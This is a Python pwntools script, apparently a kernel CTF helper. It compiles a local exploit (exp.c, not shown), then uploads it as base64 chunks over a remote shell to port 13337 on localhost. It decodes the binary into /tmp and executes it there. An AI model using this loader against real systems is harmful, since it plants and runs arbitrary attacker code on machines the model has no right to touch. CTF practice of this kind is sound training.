#!/usr/bin/env python3
# -*- encoding: utf-8 -*-
# author: roderick

from pwn import *
now_str = time.strftime('%Y-%m-%d-%H-%M-%S', time.localtime())

# 每次运行时记录日志，但是并不在屏幕中输出
context.update(log_level="debug", 
                log_console=open("/dev/null", "w"),
                os="linux", 
                arch="amd64", 
                endian="little",
                log_file=f"{now_str}.log",
                newline="\r\n")

ip = "127.0.01"
port = 13337
prefix = b"$ "
echo_length = 0x200

exp_path = "./exp.c"
exp_bin = "./exp"

use_gzip = True
musl_first = True
static_compile = True
use_pthread = True
use_optimize = True
intel_assembly = True

# sudo /bin/sh -c "apt install musl-tools musl musl-dev && ln -s /usr/include/x86_64-linux-gnu/asm /usr/include/x86_64-linux-musl/asm && ln -s /usr/include/asm-generic /usr/include/x86_64-linux-musl/asm-generic && ln -s /usr/include/linux /usr/include/x86_64-linux-musl/linux
if musl_first and os.system("which musl-gcc") == 0:
    gcc = "musl-gcc"
elif os.system("which gcc") == 0:
    gcc = "gcc"
else:
    error("No musl-gcc and gcc!")

compile_cmd = gcc + " "
compile_cmd += f"{exp_path} -o {exp_bin} -fdata-sections -ffunction-sections -w -Wl,-gc-sections "
compile_cmd += "-Os " if use_optimize else ""
compile_cmd += "-static " if static_compile else ""
compile_cmd += "-lpthread " if use_pthread else ""

if musl_first:
    compile_cmd += "-idirafter /usr/include/ -idirafter /usr/include/x86_64-linux-gnu/ "

if intel_assembly:
    compile_cmd += "-masm=intel "

if os.system(compile_cmd) != 0:
    raise RuntimeError("compile error!")

os.system(f"strip {exp_bin}")
if use_gzip:
    os.system(f"gzip -f -c {exp_bin} > {exp_bin}.gz")
    data = b64e(read(f"{exp_bin}.gz"))
else:
    data = b64e(read(f"{exp_bin}"))

assert len(data) > 0
print(f"size of data: {len(data)} bytes")
    
io = remote(ip, port)

io.sendlineafter(prefix, b"touch /tmp/exp_b64", timeout=10)

count, remain = divmod(len(data), echo_length)

print(f"count: {count} remain: {remain}")

for i in range(count):
    print(f"current round: {i+1}/{count}")
    sd = data[i * echo_length: i * echo_length + echo_length]
    io.sendlineafter(prefix, f"echo {sd} >> /tmp/exp_b64".encode(), timeout=10)
    io.recv(timeout=10)

if remain:
    io.sendlineafter(prefix, f"echo {data[-remain:]} >> /tmp/exp_b64".encode(), timeout=10)

io.recv(timeout=30)

sleep(3)
io.sendline(b"base64 -d /tmp/exp_b64 > /tmp/exp.gz")
if use_gzip:
    sleep(1)
    io.sendline(b"gzip -f -d /tmp/exp.gz")
sleep(1)
io.sendline(b"chmod +x /tmp/exp")
sleep(1)
io.sendline(b"/tmp/exp")

io.interactive()
